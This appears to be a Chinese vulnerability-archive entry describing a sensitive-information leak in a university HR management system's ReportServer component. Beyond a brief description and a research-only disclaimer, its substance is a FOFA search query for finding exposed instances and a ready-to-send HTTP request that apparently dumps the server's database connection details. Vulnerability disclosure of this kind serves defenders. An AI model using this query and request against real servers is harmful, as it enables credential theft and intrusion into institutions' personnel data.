---
title: 高校人力资源管理系统ReportServer存在敏感信息泄露漏洞
cve: ''
severity: 中危
type: 信息泄漏
vendor: ''
product: 高校人力资源管理系统ReportServer
published: '2024-10-20'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8351.html
biupoc_url: https://poc.biu.life/ti/fSOCXg12xe4g0ggRLLuuPzNu1UEWh0tKkJqLb5X6RtvEbmwZd2LzzTCbW8ogikZj782Pk4vQxDmMhwjbO-FT-tveAqC3-Nrm4GLo685_q-Eh9YBtoYBfkty1w80WlXlCe9h_
references: []
---

# 高校人力资源管理系统ReportServer存在敏感信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fSOCXg12xe4g0ggRLLuuPzNu1UEWh0tKkJqLb5X6RtvEbmwZd2LzzTCbW8ogikZj782Pk4vQxDmMhwjbO-FT-tveAqC3-Nrm4GLo685_q-Eh9YBtoYBfkty1w80WlXlCe9h_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄漏
- **影响产品**：高校人力资源管理系统ReportServer
- **收录日期**：2024-10-20
- **PoC 状态**：Public

## 描述

北京易普行科技有限公司 高校人力资源管理系统ReportServer存在敏感信息泄露漏洞，攻击者可利用此漏洞获取敏感信息。

## PoC

```http
# 高校人力资源管理系统ReportServer存在敏感信息泄露漏洞

高校人力资源管理系统ReportServer存在敏感信息泄露漏洞



## fofa

```javascript

body="FM_SYS_ID" || body="product/recruit/website/RecruitIndex.jsp"

```



![](https://cdn.nlark.com/yuque/0/2024/png/29512878/1729414884399-6be61b88-4e82-42e2-bfb0-451f6e130f92.png)



## poc

```java

GET /ReportServer?op=Fr_server&cmd=Sc_getconnectioninfo HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (X11; OpenBSD i386) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/36.0.1985.125 Safari/537.36

Accept-Encoding: gzip, deflate

Accept: */*

```



![](https://cdn.nlark.com/yuque/0/2024/png/29512878/1729415182606-37ca16b7-4b31-40ae-b37a-7350c1af4d59.png)
```

独立文件：[`pocs/2024/2024_高校人力资源管理系统reportserver存在敏感信息泄露漏洞.http`](../../pocs/2024/2024_高校人力资源管理系统reportserver存在敏感信息泄露漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8351.html
- 无
